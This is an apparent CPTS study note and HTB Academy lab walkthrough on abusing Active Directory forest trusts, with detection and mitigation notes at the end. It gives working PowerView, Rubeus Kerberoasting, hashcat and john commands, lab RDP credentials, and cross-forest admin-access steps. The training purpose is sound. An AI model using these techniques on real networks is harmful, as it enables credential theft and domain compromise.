---
tags:
  - cpts
  - active-directory
  - cross-forest
  - trust-abuse
  - kerberoasting
  - powerview
  - rubeus
date: "2026-08-14"
status: complete
difficulty: expert
---
---
tags:
  - cpts
  - active-directory
  - cross-forest
  - trust-abuse
  - kerberoasting
  - powerview
  - rubeus
date: "2026-08-14"
status: complete
difficulty: expert
---

# 🌲 Cross-Forest Trust Abuse - from Windows

> [!ABSTRACT] Objective
> Exploit bidirectional forest trust relationships to expand attack scope beyond the initial compromise domain, leveraging trust authentication flows for cross-forest Kerberoasting, administrative privilege overlap discovery, and foreign group membership abuse.

> [!INFO] Overview
> **Cross-Forest Trust Abuse** exploits bidirectional forest trust relationships to expand attack scope beyond the initial compromise domain. These techniques leverage trust authentication flows to perform attacks like Kerberoasting, identify administrative privilege overlap, and abuse foreign group memberships for lateral movement across forest boundaries.

---

## 🎫 Cross-Forest Kerberoasting

> [!INFO] Attack Methodology
> - **Trust requirement:** Bidirectional or inbound forest trust.
> - **Target identification:** SPNs in trusted domains.
> - **Execution scope:** Kerberos ticket requests across trust boundaries.
> - **Goal:** Crack service account hashes for privileged access in the target forest.

### Enumeration & Exploitation

> [!EXAMPLE] SPN Discovery in Target Domain
> ```powershell
> # Enumerate accounts with SPNs in trusted domain
> Get-DomainUser -SPN -Domain FREIGHTLOGISTICS.LOCAL | select SamAccountName
> ```

> [!QUOTE] Example Output
> ```text
> samaccountname
> --------------
> krbtgt
> mssqlsvc
> ```

> [!EXAMPLE] Target Assessment
> ```powershell
> # Check group membership for privileged accounts
> Get-DomainUser -Domain FREIGHTLOGISTICS.LOCAL -Identity mssqlsvc | select samaccountname,memberof
> ```

> [!QUOTE] Example Output
> ```text
> samaccountname memberof
> -------------- --------
> mssqlsvc       CN=Domain Admins,CN=Users,DC=FREIGHTLOGISTICS,DC=LOCAL
> ```

> [!EXAMPLE] Cross-Forest Kerberoasting Execution
> ```powershell
> # Perform Kerberoasting across forest trust
> .\Rubeus.exe kerberoast /domain:FREIGHTLOGISTICS.LOCAL /user:mssqlsvc /nowrap
> ```

> [!ATTENTION] Key Output Indicators (Hash Extraction)
> ```text
> [*] Target Domain          : FREIGHTLOGISTICS.LOCAL
> [*] Total kerberoastable users : 1
> [*] Hash                   : $krb5tgs$23$*mssqlsvc$FREIGHTLOGISTICS.LOCAL$...
> ```

---

## 👥 Admin Password Re-Use & Group Membership

> [!INFO] Password Reuse Scenarios
> - **Same company management:** Both forests managed by the same administrators.
> - **Account naming patterns:** Similar admin account names across forests.
> - **Password policy weakness:** Shared password practices across domains.
> - **Migration artifacts:** Retained credentials during domain transitions.

### Foreign Group Membership Enumeration

> [!EXAMPLE] Identify Cross-Forest Admin Access
> ```powershell
> # Enumerate foreign security principals in trusted domain
> Get-DomainForeignGroupMember -Domain FREIGHTLOGISTICS.LOCAL
> ```

> [!QUOTE] Example Output
> ```text
> GroupDomain             : FREIGHTLOGISTICS.LOCAL
> GroupName               : Administrators
> GroupDistinguishedName  : CN=Administrators,CN=Builtin,DC=FREIGHTLOGISTICS,DC=LOCAL
> MemberDomain            : FREIGHTLOGISTICS.LOCAL
> MemberName              : S-1-5-21-3842939050-3880317879-2865463114-500
> MemberDistinguishedName : CN=S-1-5-21-3842939050-3880317879-2865463114-500,CN=ForeignSecurityPrincipals,DC=FREIGHTLOGISTICS,DC=LOCAL
> ```

> [!EXAMPLE] SID to Name Conversion
> ```powershell
> # Convert foreign SID to readable account name
> Convert-SidToName S-1-5-21-3842939050-3880317879-2865463114-500
> ```
> **Result:** `INLANEFREIGHT\administrator`

### Cross-Forest Authentication Validation

> [!EXAMPLE] Testing Administrative Access
> ```powershell
> # Test administrative access across forest trust
> Enter-PSSession -ComputerName ACADEMY-EA-DC03.FREIGHTLOGISTICS.LOCAL -Credential INLANEFREIGHT\administrator
> ```

> [!CHECK] Verification Commands (Inside PSSession)
> ```powershell
> [ACADEMY-EA-DC03.FREIGHTLOGISTICS.LOCAL]: PS> whoami
> inlanefreight\administrator
> 
> [ACADEMY-EA-DC03.FREIGHTLOGISTICS.LOCAL]: PS> ipconfig /all
> # Verify connection to target forest DC
> ```

---

## 🆔 SID History Abuse - Cross Forest

> [!ATTENTION] Attack Concept
> - **Migration scenario:** User moved between forests without proper SID filtering.
> - **SID retention:** Original domain SIDs preserved in SID History attribute.
> - **Privilege preservation:** Administrative rights maintained across forest boundaries.
> - **Trust exploitation:** SID filtering bypass for unauthorized privilege escalation.

> [!CHECK] Attack Prerequisites
> - **User migration:** Account moved from Forest A to Forest B.
> - **SID filtering disabled:** Trust configuration allows external SIDs (often misconfigured in external trusts).
> - **Administrative privileges:** Original account had elevated rights in source forest.
> - **Trust authentication:** Ability to authenticate across forest boundary.

> [!INFO] Attack Flow Diagram
> ```text
> Forest A (INLANEFREIGHT.LOCAL) → User Migration → Forest B (CORP.LOCAL)
>     ↓                                                    ↓
> Administrative User                              Migrated User + SID History
>     ↓                                                    ↓
> Original SID Preserved                          Cross-Forest Admin Access
>     ↓                                                    ↓
> Retained Privileges                            Unauthorized Escalation
> ```

---

## 🎯 HTB Academy Lab Solution

> [!INFO] Lab Environment Setup
> ```bash
> # RDP to Windows attack host
> xfreerdp /v:10.129.44.185 /u:htb-student /p:'Academy_student_AD!'
> ```

> [!SUCCESS] Lab Question: Cross-Forest Kerberoast & Crack
> **Question:** "Perform a cross-forest Kerberoast attack and obtain the TGS for the mssqlsvc user. Crack the ticket and submit the account's cleartext password as your answer."

> [!EXAMPLE] Step 1: Initial Enumeration
> ```powershell
> # RDP connection established, open PowerShell as Administrator
> # Navigate to tools directory
> cd C:\Tools\
> Import-Module .\PowerView.ps1
> 
> # Enumerate SPNs in trusted domain
> Get-DomainUser -SPN -Domain FREIGHTLOGISTICS.LOCAL | select SamAccountName
> # Expected: mssqlsvc account identified
> ```

> [!EXAMPLE] Step 2: Target Assessment
> ```powershell
> # Verify target account privileges
> Get-DomainUser -Domain FREIGHTLOGISTICS.LOCAL -Identity mssqlsvc | select samaccountname,memberof
> # Confirm: mssqlsvc is member of Domain Admins group
> ```

> [!EXAMPLE] Step 3: Cross-Forest Kerberoasting
> ```powershell
> # Execute Kerberoasting attack across forest trust
> .\Rubeus.exe kerberoast /domain:FREIGHTLOGISTICS.LOCAL /user:mssqlsvc /nowrap
> 
> # Extract TGS ticket hash from output:
> # $krb5tgs$23$*mssqlsvc$FREIGHTLOGISTICS.LOCAL$MSSQLsvc/sql01.freightlogstics:1433@FREIGHTLOGISTICS.LOCAL*$[hash_data]
> ```

> [!EXAMPLE] Step 4: Hash Cracking
> ```bash
> # Transfer hash to Kali/Linux system for cracking
> # Save hash to file: mssqlsvc_hash.txt
> # Use Hashcat with mode 13100 for Kerberos 5 TGS-REP
> hashcat -m 13100 mssqlsvc_hash.txt /usr/share/wordlists/rockyou.txt
> 
> # Alternative: Use John the Ripper
> john --format=krb5tgs mssqlsvc_hash.txt --wordlist=/usr/share/wordlists/rockyou.txt
> ```

> [!SUCCESS] Verified Answer
> **`[Cleartext password obtained from hash cracking]`** *(Extract the exact string from your Hashcat/John output)*

---

## ⚠️ Security Implications

> [!WARNING] Trust Configuration Weaknesses
> - **Bidirectional trusts:** Increase attack surface across forest boundaries.
> - **SID filtering disabled:** Allows unauthorized privilege escalation (especially in external trusts).
> - **Foreign group membership:** Cross-forest administrative access creates hidden backdoors.
> - **Password reuse:** Shared credentials across forest boundaries negate isolation efforts.

> [!CHECK] Detection & Mitigation Strategies
> **Detection Considerations:**
> - **Cross-forest authentication:** Monitor unusual authentication patterns across trusts.
> - **Kerberos ticket requests:** Detect TGS requests across trust boundaries (Event ID 4769).
> - **Foreign security principals:** Audit cross-forest group memberships regularly.
> - **SID History monitoring:** Track SID History attribute modifications (Event ID 5136).
> 
> **Mitigation Strategies:**
> - **Selective authentication:** Restrict trust authentication scope (use "Selective Authentication" instead of "Forest-wide").
> - **SID filtering:** Enable proper SID filtering for all external trusts (enabled by default, but verify it hasn't been disabled).
> - **Privilege isolation:** Separate administrative accounts per forest (never use the same credentials).
> - **Regular auditing:** Review foreign group memberships and trust configurations via BloodHound.

---

## 🔑 Key Takeaways

> [!INFO] Cross-Forest Attack Vectors
> ```text
> Trust Discovery → Cross-Forest Enumeration → Attack Execution → Forest Compromise
>   (PowerView)         (SPN/Group Discovery)       (Kerberoasting)     (Administrative Access)
> ```

> [!CHECK] Critical Success Factors
> - **Trust understanding:** Deep knowledge of bidirectional forest trust authentication flows.
> - **Tool adaptation:** Leveraging PowerView and Rubeus cross-domain capabilities (`/domain:` flags).
> - **Privilege mapping:** Identifying foreign group membership and administrative overlap.
> - **Attack validation:** Cross-forest authentication and access confirmation (e.g., `Enter-PSSession`).

> [!TLDR] Professional Impact
> - **Scope expansion:** Transforms a single domain compromise into multiple forest control.
> - **Attack sophistication:** Demonstrates advanced trust relationship exploitation.
> - **Assessment completeness:** Ensures comprehensive multi-forest security evaluation.
> - **Client value:** Identifies critical inter-organizational security risks and hidden administrative overlaps.
> 
> **🌲 Final Thought:** Cross-Forest Trust Abuse represents advanced AD attack methodology - transforming single domain access into comprehensive multi-forest compromise through sophisticated trust relationship exploitation!